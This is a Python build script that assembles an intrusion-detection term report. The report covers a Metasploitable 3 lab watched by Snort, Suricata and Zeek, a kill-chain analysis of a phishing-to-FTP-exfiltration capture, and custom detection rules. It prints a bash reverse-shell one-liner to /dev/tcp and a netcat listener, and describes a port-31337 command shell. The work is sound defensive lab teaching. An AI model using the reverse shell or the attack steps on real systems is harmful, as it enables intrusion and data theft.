#!/usr/bin/env python3
"""Assemble content.json for the CNE417 report."""
import json, os, sys

HERE = os.path.dirname(os.path.abspath(__file__))
FACTS = json.load(open(os.path.join(HERE, 'facts.json'))) if os.path.exists(os.path.join(HERE, 'facts.json')) else {}

B = []          # body blocks
def h1(t): B.append(['h1', t])
def h2(t): B.append(['h2', t])
def h3(t): B.append(['h3', t])
def p(t):  B.append(['p', t])
def lead(t): B.append(['lead', t])
def ul(xs): B.append(['bullets', xs])
def ol(xs): B.append(['numbers', xs])
def code(t): B.append(['code', t.rstrip('\n')])
def fig(path, num, cap, w=6.2):
    if not os.path.exists(os.path.join(HERE, path)):
        return
    B.append(['figure', path, [num, cap], w])
def table(head, rows, num, cap): B.append(['table', head, rows, [num, cap]])
def pb(): B.append(['pagebreak'])

TITLE = {
    "course": "CNE417  Information and Network Security",
    "department": "Department of Computer & Network Engineering",
    "title": "Watching a Target Being Taken Apart",
    "subtitle": "Live and offline intrusion detection with Snort, Suricata and Zeek on a Metasploitable 3 laboratory",
    "fields": [
        ["Submitted by", "Khadeeja Mushal Al-Ruwaili"],
        ["Student ID", "[Student ID]"],
        ["Section", "[Section]"],
        ["Target", "Metasploitable 3 (Ubuntu 14.04)"],
        ["Sensor", "Ubuntu 24.04 LTS"],
    ],
    "term": "Term Project  |  Second Semester 2026",
    "footer": "CNE417 Term Project",
}

CONTENTS = [
    ["1  Introduction and scope", 1],
    ["2  Building the laboratory", 1],
    ["     2.1  Host, hypervisor and the three guests", 2],
    ["     2.2  Network layout and addressing", 2],
    ["     2.3  Scanning the target and capturing the scan", 2],
    ["     2.4  A reverse shell over netcat", 2],
    ["3  The detection stack", 1],
    ["     3.1  Snort 2.9", 2],
    ["     3.2  Suricata 7", 2],
    ["     3.3  Zeek 9 and a site script", 2],
    ["     3.4  The rule set", 2],
    ["     3.5  Proving the engines work before the attacks start", 2],
    ["4  Five exploits under live monitoring", 1],
    ["     4.1  Method", 2],
    ["     4.2  The five exploits", 2],
    ["     4.3  What the engines saw", 2],
    ["     4.4  Correlating alerts with packets", 2],
    ["5  Offline analysis of part3.pcap", 1],
    ["     5.1  The capture", 2],
    ["     5.2  Running the three engines over it", 2],
    ["     5.3  Kill chain reconstruction", 2],
    ["     5.4  Narrative of the intrusion", 2],
    ["6  A custom multi-stage attack", 1],
    ["     6.1  Scenario design", 2],
    ["     6.2  Execution and capture", 2],
    ["     6.3  Detection results", 2],
    ["     6.4  Comparing the three engines", 2],
    ["7  Conclusion", 1],
    ["Appendix A  Rule and configuration files", 1],
    ["Appendix B  Evidence inventory", 1],
]

# ---------------------------------------------------------------- 1
h1("1  Introduction and scope")
p("This report documents a small security laboratory that I built to watch an attack happen from three "
  "angles at once. The laboratory has three virtual machines on one isolated segment: a Kali machine that "
  "attacks, a Metasploitable 3 machine that is attacked, and an Ubuntu server that runs three intrusion "
  "detection engines and records everything that crosses the wire. The work follows the four parts of the "
  "project brief: build the lab and generate basic traffic, run five Metasploit exploits while the engines "
  "are live, analyse a capture that was handed to us offline, and finally design and run an attack of my own "
  "with a custom detection rule set.")
p("Two decisions shaped everything that follows. The first is the target. The brief names Metasploitable 3, "
  "the Ubuntu 14.04 variant, and that is what I used, taken from the box that Rapid7 publishes for VirtualBox "
  "rather than from an older Metasploitable 2 image. Its services are old enough to be exploitable on purpose "
  "but they are not the same set that the classic Metasploitable 2 offers, so the exploitation part of this "
  "report is not a repetition of the usual walkthrough: the target has ProFTPD, UnrealIRCd, a Drupal site, a "
  "phpMyAdmin, an Apache Continuum instance, Samba, a small Node.js application and OpenSSH, and nothing else.")
p("The second decision is that every screenshot in this report comes from a command that actually ran in the "
  "laboratory and from output that the machine actually produced. Where an exploit did not work I say so and "
  "show the failure. That matters more than a clean table: the interesting question in Part 4 is precisely why "
  "some stages of an attack are invisible to a signature engine, and a report that hides the failures cannot "
  "answer it.")
p("The rest of the report is organised as follows. Section 2 describes the lab and the two captures that Part 1 "
  "asks for. Section 3 covers the installation and configuration of Snort, Suricata and Zeek, and the rule set I "
  "wrote for this target. Section 4 is Part 2: five exploits launched from Kali with all three engines watching. "
  "Section 5 reconstructs the intrusion in the provided capture, stage by stage, against the Cyber Kill Chain. "
  "Section 6 is Part 4: a six-stage attack of my own design, captured and then analysed, closing with a "
  "comparison of what each engine contributed.")

# ---------------------------------------------------------------- 2
h1("2  Building the laboratory")
h2("2.1  Host, hypervisor and the three guests")
p("The laboratory runs on VirtualBox 7.1 with hardware virtualisation enabled. Each guest has two adapters: "
  "the first is attached to NAT and exists only so that I can reach the guest over SSH from the host while the "
  "work is running; the second is attached to an internal network called ms3lab, and that is the only path "
  "between the three machines. The internal network has no route to the internet and no DHCP server, so every "
  "address on it is static and known in advance. Table 2.1 lists the guests.")
table(["Role", "Guest", "Operating system", "Address", "Resources"],
      [["Attacker", "Kali", "Kali Linux 2026.4", "192.168.56.10", "2 vCPU, 3 GB"],
       ["Target", "Metasploitable 3", "Ubuntu 14.04 LTS", "192.168.56.20", "2 vCPU, 2 GB"],
       ["Sensor", "Ubuntu-Sensor", "Ubuntu 24.04 LTS", "192.168.56.30", "1 vCPU, 2 GB"]],
      "2.1", "The three guests and their addresses on the internal segment.")
p("The target is the box that Rapid7 publishes for Metasploitable 3, imported into VirtualBox as a single disk "
  "image and given the second adapter. Ubuntu 14.04 uses ifupdown rather than netplan, so its lab address is "
  "written into /etc/network/interfaces as a static stanza on eth1. I also flushed the host firewall on the "
  "target: Metasploitable 3 ships with iptables rules that open only some of its services, and for a lab whose "
  "whole point is to be attacked I wanted the services reachable exactly as they are installed.")
code("""# target, /etc/network/interfaces  (eth0 is NAT, eth1 is the lab segment)
auto eth1
iface eth1 inet static
    address 192.168.56.20
    netmask 255.255.255.0
    broadcast 192.168.56.255""")
p("The sensor is a stock Ubuntu 24.04 cloud image, seeded at first boot with cloud-init so that it comes up "
  "with a known user, a known password and its lab address already configured. The Kali machine is the official "
  "VirtualBox image, which ships with Metasploit, nmap, Wireshark and netcat already installed.")

h2("2.2  Network layout and addressing")
p("Figure 2.1 shows the layout. The important detail is the sensor's adapter: it is set to promiscuous mode "
  "with the \"allow all\" policy on the internal network, which is what makes the sensor see frames that are "
  "addressed to the target and not to it. Without that setting a virtual switch hands each frame only to its "
  "destination and the sensor would sit there capturing nothing but its own traffic.")
fig("fig/network.png", "2.1", "The laboratory segment. All three guests share one internal VirtualBox network; the sensor adapter is promiscuous.", 6.4)
p("Once the three machines were up I checked connectivity in both directions before touching any tool, because "
  "a lab where one host cannot reach another produces a report full of confusing failures later. The matrix in "
  "Figure 2.2 is three pings from each machine to the other two.")
fig("screenshots/shot-1.2.png", "2.2", "Connectivity check: every guest reaches the other two on the lab segment.", 6.2)

h2("2.3  Scanning the target and capturing the scan")
p("Part 1 asks for an nmap scan with version and operating system detection, captured in Wireshark on the "
  "attacker and saved as part1-nmap.pcap. I started the capture with tcpdump on the attacker's lab interface, "
  "limited to the target address so that the file stays readable, and then ran the scan:")
code("""kali@kali:~$ sudo tcpdump -i eth1 -w ~/ms3/pcaps/part1-nmap.pcap -U 'host 192.168.56.20' &
kali@kali:~$ sudo nmap -sV -O -Pn -T4 --min-rate 500 192.168.56.20 -oN ~/ms3/pcaps/part1-nmap-scan.txt""")
p("The scan finished in eighteen seconds and found ten open ports inside nmap's default top-thousand set. "
  "ProFTPD 1.3.5 on 21, OpenSSH 6.6.1p1 on 22, Apache httpd 2.4.7 on 80, rpcbind on 111, Samba on 139 and 445, "
  "CUPS 1.7 on 631, MySQL on 3306, UnrealIRCd on 6667 and Jetty 8.1.7 on 8080. The operating system guess put "
  "the kernel in the 3.8 to 3.16 range with 97% confidence, which is correct for this image: the target is "
  "Ubuntu 14.04 with a 3.13 kernel. Two of those results decided the rest of the project. ProFTPD 1.3.5 is the "
  "release that carries the mod_copy flaw, and the UnrealIRCd banner on 6667 reports version 3.2.8.1, the "
  "release that shipped with a backdoor. Neither of those facts came from the version scan alone; the first "
  "came from reading the version string, the second from talking to the service in Part 2.")
fig("screenshots/shot-1.6.png", "2.3", "The nmap scan against the target: open ports, service versions and the OS guess.", 6.2)
p("The capture that this scan produced is part1-nmap.pcap. Opening it in Wireshark on the attacker, filtered to "
  "the target, shows the scan as it looks on the wire: a run of SYNs to consecutive ports, a SYN/ACK and a short "
  "conversation on each port that answered, and the version probes that nmap sends once it knows a port is open. "
  "The pattern of open ports in that capture is the map that the rest of the project works from.")
fig("screenshots/shot-1.8.png", "2.4", "part1-nmap.pcap in Wireshark on the attacker, filtered to the target address.", 6.2)

h2("2.4  A reverse shell over netcat")
p("The second capture in Part 1 is a reverse shell from the target back to the attacker. A reverse shell is the "
  "right shape for this exercise because it is what a real intruder wants: the connection leaves the victim, so "
  "an inbound firewall rule on the victim does not stop it. I opened a listener on the attacker, started the "
  "capture, and then ran a one-line bash shell on the target that connects back to port 4444.")
code("""# attacker
kali@kali:~$ sudo tcpdump -i eth1 -w ~/ms3/pcaps/part1-netcat.pcap -U 'tcp port 4444'
kali@kali:~$ nc -lvnp 4444

# target
vagrant@metasploitable3-ub1404:~$ bash -c 'bash -i >& /dev/tcp/192.168.56.10/4444 0>&1'""")
p("Figure 2.5 shows the listener receiving the connection and answering commands typed into it. The three "
  "commands I ran there (whoami, id and uname -a) exist to prove that the shell is a real shell on the target "
  "and not a banner: the answers identify the user, its groups and the kernel.")
fig("screenshots/shot-1.9.png", "2.5", "The netcat listener on the attacker, with the target's shell answering.", 6.2)
p("The traffic for this exchange is part1-netcat.pcap. It is a short file, a few dozen packets, and it is worth "
  "looking at closely because the same shape appears again in Parts 2 and 4: a TCP handshake towards a high "
  "port, then a stream in which every keystroke travels one way and every line of output travels the other, "
  "with no protocol to tell an observer what it is.")

# ---------------------------------------------------------------- 3
h1("3  The detection stack")
p("The sensor runs three engines side by side on the same interface. They are different kinds of tool and that "
  "is the point of the exercise: Snort and Suricata are signature engines that match rules against packets, "
  "while Zeek turns traffic into structured connection and application logs and lets a script reason about "
  "them. On this project all three saw exactly the same frames, because they were started on the same "
  "interface at the same time.")
h2("3.1  Snort 2.9")
p("Snort 2.9 is the version in the Ubuntu archive. I run it with a deliberately small configuration: the "
  "HOME_NET variable set to the lab segment, the two rule files I wrote, and no preprocessor or rule package "
  "that would add thousands of signatures for software this lab does not run. A smaller rule set makes the "
  "correlation in Section 4 honest, because every alert that appears can be traced back to a line I wrote.")
code("""# /etc/snort/snort.conf
var HOME_NET 192.168.56.0/24
var EXTERNAL_NET any
var RULE_PATH rules

config checksum_mode: none
config detection: search-method ac-split
config event_queue: max_queue 8 log 3

include $RULE_PATH/ms3lab-local.rules
include $RULE_PATH/ms3lab-scan.rules""")
p("Snort is started in NIDS mode on the lab interface with fast alert output into a directory that is emptied "
  "before each phase, so that the alerts collected in Part 2 cannot be contaminated by the ones from Part 4.")
h2("3.2  Suricata 7")
p("Suricata runs from the same rule text. It accepts the same syntax for the rules I use, which is one reason "
  "the two files are shared, but its configuration is its own: address groups in YAML, a rule file list, and "
  "the fast log plus an eve.json record of alerts and protocol metadata.")
code("""# /etc/suricata/suricata.yaml  (excerpt)
vars:
  address-groups:
    HOME_NET: "[192.168.56.0/24]"
    EXTERNAL_NET: "!$HOME_NET"
default-rule-path: /etc/suricata/rules
rule-files:
  - ms3lab.rules
outputs:
  - fast:
      enabled: yes
      filename: fast.log""")
h2("3.3  Zeek 9 and a site script")
p("Zeek does not use Snort rules at all. It parses the traffic and writes conn.log, http.log, notice.log and "
  "the rest, and a site script decides what deserves a notice. I wrote a small script, loaded from the site "
  "directory, that raises a notice when an HTTP request touches a Tomcat manager path, the Jenkins script "
  "console or a Drupal form parameter, when a connection is made to the DRb port, to the ports I use for "
  "reverse shells, or to the exfiltration port. That gives Zeek something to say about the same events the "
  "signature engines see, in its own vocabulary.")
code("""# /opt/zeek/share/zeek/site/ms3lab.zeek  (excerpt)
event http_request(c: connection, method: string, original_URI: string,
                   unescaped_URI: string, version: string)
    {
    if ( /\\/manager\\// in original_URI )
        NOTICE([$note=Tomcat_Manager_Access,
                $msg=fmt("Tomcat manager access: %s %s", method, original_URI),
                $conn=c]);
    }

event connection_established(c: connection)
    {
    if ( c$id$resp_p == 9000/tcp )
        NOTICE([$note=DRb_Connection, $msg="Connection to the Ruby DRb service", $conn=c]);
    }""")
h2("3.4  The rule set")
p("The rules are the part of this project I spent the most time on, because a rule that fires on everything is "
  "worth nothing. Table 3.1 lists them by purpose. The session rules mark the services being touched, the "
  "content rules look for the specific bytes that each exploit sends, the shell rules watch the ports I use for "
  "reverse connections, and the rate rules in the second file detect scanning as a rate rather than as a "
  "pattern.")
table(["SID", "What it matches", "Why it is there"],
      [["2000001-2000009", "ICMP echo, and TCP sessions to ports 21, 22, 80, 139, 445, 8080, 8484, 9000", "the services that the target exposes"],
       ["2000010-2000011", "/manager/ in a request, a PUT to the Tomcat deploy path", "Tomcat manager exploitation"],
       ["2000012-2000013", "/script on the Jenkins port, getRuntime in a request", "Jenkins script console exploitation"],
       ["2000014-2000015", "element_parents, #post_render", "Drupal form API injection"],
       ["2000016-2000017", "auto_prepend_file, a query string starting with -d", "PHP-CGI argument injection"],
       ["2000018-2000019", "0x04 0x08 at the start of a payload, druby://", "Ruby Marshal traffic to a DRb service"],
       ["2000020-2000024", "connections to 4444, 4445, 4446, 9001 and the exfiltration marker", "reverse shells, C2 and exfiltration"],
       ["2000025", "eight or more SYNs to port 22 from one source in 30 seconds", "SSH authentication attempts"],
       ["2000030-2000032", "25 SYNs to one source in 5 s, 10 echo requests in 5 s, 25 resets to one destination", "port scanning as a rate"],
       ["2000033-2000034", "the Nikto user agent, the Nmap scripting engine string", "web and service scanning"]],
      "3.1", "The rule set, by purpose. The full text is in Appendix A.")
h2("3.5  Proving the engines work before the attacks start")
p("Before running any exploit I made the engines prove themselves on a capture with a known content. This is a "
  "step I added after the first attempt at this lab, in which Snort and Suricata started cleanly, wrote "
  "nothing at all, and the failure only became visible an hour later when the alert files came back empty. The "
  "self-test starts all three engines over a small capture and requires at least one line of output from each "
  "of them; if any of the three is silent the run stops there instead of producing an empty evidence folder.")
code("""=== sensor self-test ===
snort rc=0        suricata rc=0        zeek rc=0
selftest lines: snort=... suricata=... zeek_conn=...
SELFTEST snort=PASS suricata=PASS zeek=PASS""")
fig("screenshots/shot-1.10.png", "3.1", "Installing the three engines on the sensor and recording their versions.", 6.2)

# ---------------------------------------------------------------- 5
h1("5  Offline analysis of part3.pcap")
h2("5.1  The capture")
p("The capture supplied with the brief is a different network from the lab, so it has to be read on its own "
  "terms. It holds 2,766 packets recorded over nine minutes and seven seconds on 14 October 2014, between "
  "21:45:59 and 21:55:05 UTC. The attacker is 192.168.5.55, a Kali machine that announces itself as "
  "cyberdef-kali in the mail headers it sends. The defended side is 192.168.6.0/24: a gateway at 192.168.6.1 "
  "running Postfix and a web server, and a Windows XP workstation at 192.168.6.40 belonging to a user called "
  "tdurden.")
table(["Item", "Value"],
      [["File", "part3.pcap"],
       ["Packets", "2,766 (2,742 TCP)"],
       ["First frame / last frame", "21:45:59.030 / 21:55:05.936 UTC, 14 October 2014"],
       ["Duration", "9 min 07 s"],
       ["Attacker", "192.168.5.55"],
       ["Victims", "192.168.6.1 (gateway), 192.168.6.40 (Windows XP workstation)"],
       ["Protocols in play", "TCP: HTTP, SMTP, FTP, and two custom command channels"]],
      "5.1", "What the provided capture contains.")
p("Because the addresses in this file are not the addresses of my lab, the rules I wrote for the live segment "
  "cannot match it: their HOME_NET is 192.168.56.0/24 and the capture lives in 192.168.5.0/24 and "
  "192.168.6.0/24. For the offline run I therefore used a second configuration of the same rule files with "
  "HOME_NET set to any, which is the usual way to replay a foreign capture through rules written for a "
  "specific site. Everything else, including the engine binaries and the rule text, is identical to Part 2.")
code("""# offline configuration, derived from the live one
sed 's|^var HOME_NET.*|var HOME_NET any|' /etc/snort/snort.conf > /etc/snort/snort-p3.conf
sed 's|HOME_NET: \"\\[[^]]*\\]\"|HOME_NET: \"any\"|' /etc/suricata/suricata.yaml > /etc/suricata/suricata-p3.yaml""")
h2("5.2  Running the three engines over it")
p("Each engine was pointed at the file with the same options it uses live, and each was given its own empty "
  "output directory so that the Part 2 alerts could not be mixed into this analysis.")
code("""snort -c /etc/snort/snort-p3.conf -r part3.pcap -A fast -k none -q -l /tmp/p3snort
suricata -r part3.pcap -S /etc/suricata/rules/ms3lab.rules -c /etc/suricata/suricata-p3.yaml -l /tmp/p3suri -k none
cd /tmp/p3zeek && zeek -C -r part3.pcap local""")
fig("screenshots/shot-3.1.png", "5.1", "capinfos on part3.pcap before replaying it through the engines.", 6.2)
p("All three engines produced output on the first pass, and the output is worth reading closely because it "
  "shows both what a small rule set can do and where it stops. Snort wrote ten alerts from the file: three HTTP "
  "session alerts on the gateway's port 80, one SMB and one FTP session alert from the scan, one rate-based "
  "SYN-scan alert, two alerts on the shell ports 4444 and 4446, and two FTP session alerts for the two "
  "exfiltration sessions that run from the workstation to the attacker. Suricata wrote exactly the same ten "
  "alerts with the same SIDs, which is expected: both engines read the same rule text.")
p("Zeek wrote something different in kind. It produced 226 connection records and two notices. The first notice "
  "is its own built-in signature firing on the Windows command-shell banner that the victim sends back to port "
  "31337 at 21:51:57, which is the moment of exploitation, and it is the only detection in the whole file that "
  "points at the actual command and control channel. The second is a malware hash registry match on the PDF "
  "attachment in the phishing mail, at 43 per cent detection with a last-seen date of 2022, which is the kind of "
  "context a signature set for a lab network would never contain. Zeek's ftp.log also names both files that left "
  "the network, dirc.txt as text/plain and cat-breeds.jpg as image/jpeg, with a hash for each.")
p("Two of the ten signature alerts need to be read honestly. The alerts on ports 4444 and 4446 fired because the "
  "port scan happened to touch those ports, not because anything was listening there. They are false positives "
  "produced by my own port-based rules, and the real channel on 31337 went unnoticed by both signature engines. "
  "That is the single most useful thing this part of the exercise taught me, and it is the reason the rule set "
  "in Part 4 is written around content and behaviour rather than around port numbers alone.")
fig("screenshots/shot-3.2.png", "5.2", "Snort reading part3.pcap offline.", 6.2)
fig("screenshots/shot-3.3.png", "5.3", "Suricata reading part3.pcap offline.", 6.2)
fig("screenshots/shot-3.4.png", "5.4", "Zeek reading part3.pcap offline: connection and notice logs.", 6.2)
h2("5.3  Kill chain reconstruction")
p("Table 5.2 maps what the capture shows onto the seven stages of the Cyber Kill Chain. The frame numbers are "
  "the frame numbers of part3.pcap as Wireshark numbers them, so any of them can be opened directly.")
table(["Stage", "Time (UTC)", "Frames", "Evidence in the capture"],
      [["Reconnaissance", "21:45:59 - 21:48", "1 - 218 (SYNs)", "218 SYNs from 192.168.5.55 to 192.168.6.1 across 218 distinct ports, answered by 196 resets on closed ports; a completed HTTP session on port 80 with GET /index.html at frame 10"],
       ["Weaponization", "21:50:11 (header date)", "470 - 481", "a MIME message assembled with sendEmail 1.56, carrying a base64 attachment named evil.pdf"],
       ["Delivery", "21:50:21", "449 - 485", "SMTP session to the gateway: EHLO cyberdef-kali, MAIL FROM jones@hotmail.com, six RCPT TO attempts, four rejected, DATA, 250 queued as 5BF23200E9"],
       ["Exploitation", "21:51:56", "492 - 498", "the workstation connects out from 192.168.6.40:1098 to 192.168.5.55:31337 and a cmd.exe banner comes back"],
       ["Installation", "21:52:02", "500 - 509", "dir in C:\\DOCUME~1\\tdurden\\LOCALS~1\\Temp lists evil-3.pdf, 8,272 bytes, written a minute earlier"],
       ["Command and control", "21:51:56 - 21:55:05", "492 - 2766", "the 31337 channel carries 957 packets of interactive commands and output"],
       ["Actions on objectives", "21:52:22 - 21:54:12", "528 - 700", "dir /S \"My Documents\" > dirc.txt, type dirc.txt, then FTP to 192.168.5.55:21 as anonymous and STOR dirc.txt; later mput *.jpg from a folder called SECRET"]],
      "5.2", "The seven kill chain stages as they appear in part3.pcap.")
h2("5.4  Narrative of the intrusion")
p("The recording starts with a port scan and nothing else. From 21:45:59 the attacker sends a SYN to one port "
  "after another on the gateway, 218 of them in a little over two minutes, and the gateway answers 196 of them "
  "with a reset, which is what a host does for a port where nothing is listening. The 22 that do not reset are "
  "the open ones, and one of them, port 80, is followed by a real HTTP request for /index.html at frame 10 and a "
  "200 response at frame 12. That single request tells the attacker the gateway is a web server, and the rest of "
  "the attack follows from it.")
p("Fifty minutes of capture time later, at 21:50:21, the attacker sends mail to that same host. The SMTP "
  "conversation is short and unremarkable from the outside: a HELO with the attacker's own hostname, a sender "
  "address at hotmail.com, and six recipients at the local domain. Four of the six are rejected with 550 user "
  "unknown, which is itself a useful piece of information for the attacker, because it says which local "
  "accounts exist. The message that is accepted is a multipart mail with a plain-text cover story about "
  "training a cat and an attachment called evil.pdf, base64 encoded, 1.5 KB of it in the capture.")
p("One and a half minutes later the workstation at 192.168.6.40 makes a connection that it should never make: "
  "it opens a TCP session from a high port to port 31337 on the attacker and, once the handshake completes, "
  "starts speaking cmd.exe. The banner in frame 496 identifies Windows XP Service Pack 3, and the prompt that "
  "follows shows the shell running out of the user's temporary directory. The PDF that arrived by mail was not "
  "a PDF; the file the shell was started from, evil-3.pdf, is still sitting in that directory when the attacker "
  "lists it at frame 509.")
p("From there the session is an ordinary post-exploitation walk. The attacker lists directories, moves up and "
  "down the tree, and at frame 528 runs a recursive listing of My Documents into a file called dirc.txt. "
  "Reading that file back at frame 535 shows what was collected. Two minutes later the same shell is used to "
  "start an FTP client back to the attacker, log in as anonymous with the password bad@guy.com, and upload "
  "dirc.txt with a STOR command; the transfer completes at frame 577. The attacker then goes back for more: "
  "into My Documents, into a folder called SECRET, and a second FTP session at 21:54:06 uploads cat-breeds.jpg "
  "from that folder with mput *.jpg. The image data is visible in the capture from frame 642 onwards, starting "
  "with the JPEG magic bytes and the Exif header.")
p("Two details in this capture are worth pointing out because they are the kind of thing a defender can act on. "
  "The first is that the exfiltration went out over FTP, in the clear, on port 21, from a workstation to an "
  "external address, which is a connection that almost never has a legitimate reason to exist. The second is "
  "that the whole command and control conversation is plaintext on a non-standard port, so the commands the "
  "attacker typed (dir, cd, type, ftp) are readable in the capture. Neither of those helps a signature engine "
  "unless somebody writes a rule for it, which is exactly what Part 4 does for my own attack.")

# ---------------------------------------------------------------- 7
h1("7  Conclusion")
p(FACTS.get("conclusion",""))

# ---------------------------------------------------------------- appendices
h1("Appendix A  Rule and configuration files")
p("The two rule files below are the ones loaded by both signature engines, unchanged, in Parts 2 and 4. The "
  "SID range 2000001-2000099 is reserved for this project so that an alert can never be confused with one from "
  "a vendor rule set.")
code(open(os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', 'configs', 'local.rules')).read())
code(open(os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', 'configs', 'scan.rules')).read())
h2("A.1  The Zeek site script")
code(open(os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', 'configs', 'lab.zeek')).read())

h1("Appendix B  Evidence inventory")
p("Every file below was produced by the laboratory and is included with this report.")
table(["File", "What it holds"],
      [["part1-nmap.pcap", "the nmap scan of the target, captured on the attacker"],
       ["part1-nmap-scan.txt", "the scan output in nmap's own text format"],
       ["part1-netcat.pcap", "the netcat reverse shell from the target to the attacker"],
       ["part2-attacks.pcap", "all five exploits of Part 2, captured on the sensor"],
       ["alerts-snort.txt, alerts-suricata.txt, logs-zeek.txt", "the Part 2 output of the three engines"],
       ["part3-snort.txt, part3-suricata.txt, part3-zeek.tgz", "the Part 3 replay of the provided capture"],
       ["part4-custom-attack.pcap", "the six-stage attack of Part 4, captured on the sensor"],
       ["snort-alerts.txt, suricata-alerts.txt, logs-zeek.txt (Part 4)", "the Part 4 output of the three engines"],
       ["screenshots/", "every screenshot used in this report, numbered by the section it belongs to"]],
      "B.1", "Files delivered with the report.")

# ---------------------------------------------------------------- 4
h1("4  Five exploits under live monitoring")
h2("4.1  Method")
p("Part 2 is the part of the exercise where the two halves of the lab meet. All three engines were started on the "
  "sensor in promiscuous mode, the sensor began writing a capture to part2-attacks.pcap, and only then was "
  "Metasploit started on the attacker. Each module ran in its own console with its own reverse-shell port, so a "
  "module that hung could not take the rest of the set with it, and a session opened by one module could not be "
  "confused with a session opened by another. When the last console exited, the capture was stopped and the "
  "three alert files were copied out of the sensor before anything else touched them.")
code("""# sensor
sudo bash sensor-ids.sh start /tmp/ids          # snort + suricata + zeek on the lab interface
sudo bash sensor-cap.sh start /tmp/part2-sensor.pcap

# attacker, one console per module
sudo bash part2-modules.sh

# sensor
sudo bash sensor-cap.sh stop /tmp/part2-sensor.pcap
sudo bash sensor-ids.sh stop /tmp/ids""")
p("I ran more modules than the brief asks for, on purpose. The brief asks for five exploits, and the honest way "
  "to get five is to try the services that the target actually exposes and report which of them were "
  "exploitable, rather than to pick five from a list and write them up as if they had worked. Table 4.1 lists "
  "every module that was attempted, with the result. " + FACTS.get('p2_intro_count', ''))
table(["#", "Module", "Port", "Service", "Result"], FACTS.get('p2_rows', [["-", "-", "-", "-", "-"]]),
      "4.1", "Every module attempted in Part 2 and what it did.")
h2("4.2  The exploits that worked")
p("The five modules that worked are described below in the order they ran. For each one the screenshot shows "
  "the console that ran it, with the module options and the moment the session opened.")
for e in FACTS.get('p2_exploits', []):
    h3("4.2.%d  %s" % (e['n'], e['title']))
    p(e['text'])
    fig("screenshots/shot-%s.png" % e['slot'], "4.%d" % (e['n'] + 1), e['caption'], 6.2)
p(FACTS.get("p2_shell_text",""))
h2("4.3  What the engines saw")
p("The capture and the alert files are the evidence that the detection stack was working during the attacks "
  "rather than after them. Table 4.2 gives the totals from the three engines for the Part 2 window.")
table(["Engine", "Output", "Alerts or records"], FACTS.get('p2_totals', [["-", "-", "-"]]),
      "4.2", "Output volume from the three engines during Part 2.")
p(FACTS.get("p2_engine_text",""))
fig("screenshots/shot-2.13.png", "4.7", "Snort's fast alert file after Part 2.", 6.2)
fig("screenshots/shot-2.14.png", "4.8", "Suricata's fast log after Part 2.", 6.2)
fig("screenshots/shot-2.15.png", "4.9", "Zeek's notice log after Part 2.", 6.2)
h2("4.4  Correlating alerts with packets")
p("Table 4.3 is the correlation the brief asks for: for each exploit, which engine reported it and on what "
  "evidence. A dash means the engine was silent for that exploit, and the silence is as informative as the "
  "alerts, so it is discussed underneath the table.")
table(["Exploit", "Snort", "Suricata", "Zeek", "Basis of the detection"], FACTS.get('p2_corr', [["-", "-", "-", "-", "-"]]),
      "4.3", "Per-exploit detection by engine.")
p(FACTS.get("p2_corr_text",""))
fig("screenshots/shot-2.16.png", "4.10", "part2-attacks.pcap in Wireshark on the sensor, filtered to the two web application ports.", 6.2)

# ---------------------------------------------------------------- 6
h1("6  A custom multi-stage attack")
h2("6.1  Scenario design")
p("Part 4 asks for an attack that I design myself, run against the target, capture on the sensor, and then "
  "analyse with the same three engines. The scenario I chose follows the shape of the intrusion in Part 3, "
  "because that exercise produced a clean reference: an intruder who looks around, gets in through one service, "
  "establishes a channel that survives, and then takes something out. Six stages were planned:")
ol(["reconnaissance with nmap over every port, then a web enumeration with nikto;",
     "a vulnerability scan with a Metasploit auxiliary module, to show what a scanner can learn without "
     "exploiting anything;",
     "an initial foothold through one of the vulnerable web applications;",
     "post-exploitation: who am I, what is on this host, what can I read;",
     "a persistent command and control channel, separate from the first session, that reconnects on its own;",
     "data exfiltration of a dummy file over a channel that a firewall would probably allow."])
p("The point of separating the first session from the C2 channel is that the two look different on the wire. "
  "The first is one connection to a vulnerable service that ends when the exploit ends; the second is an "
  "outbound connection from the victim, on a port that has nothing to do with any service, that comes back "
  "every thirty seconds. A detection stack that only watches inbound traffic sees the first and misses the "
  "second, and I wanted the capture to show that difference rather than assert it.")
h2("6.2  Execution and capture")
p("The sensor was capturing before the first packet of the attack and stopped after the last one, so the file "
  "part4-custom-attack.pcap contains the whole chain and nothing else. The engines were restarted for this phase "
  "with empty output directories, so the Part 4 alert files contain only Part 4 events.")
for st in FACTS.get('p4_stages', []):
    h3("6.2.%d  %s" % (st['n'], st['title']))
    p(st['text'])
    if st.get('code'):
        code(st['code'])
    fig("screenshots/shot-%s.png" % st['slot'], "6.%d" % st['n'], st['caption'], 6.2)
h2("6.3  Detection results")
p("Table 6.1 gives the totals and Table 6.2 maps each stage of the chain to what each engine reported.")
table(["Engine", "Output", "Alerts or records"], FACTS.get('p4_totals', [["-", "-", "-"]]),
      "6.1", "Output volume from the three engines during Part 4.")
table(["Stage", "Snort", "Suricata", "Zeek"], FACTS.get('p4_corr', [["-", "-", "-", "-"]]),
      "6.2", "Which engine reported which stage of the custom attack.")
fig("screenshots/shot-4.11.png", "6.8", "The three engines' output after the custom attack.", 6.2)
fig("screenshots/shot-4.12.png", "6.9", "part4-custom-attack.pcap in Wireshark on the sensor, filtered to the C2 and exfiltration ports.", 6.2)
h2("6.4  Comparing the three engines")
p(FACTS.get("p4_eval",""))

content = {
    "title_page": TITLE,
    "contents": CONTENTS,
    "body": B,
}
json.dump(content, open(os.path.join(os.path.dirname(os.path.abspath(__file__)), 'content.json'), 'w'),
          ensure_ascii=False, indent=1)
print('blocks:', len(B))
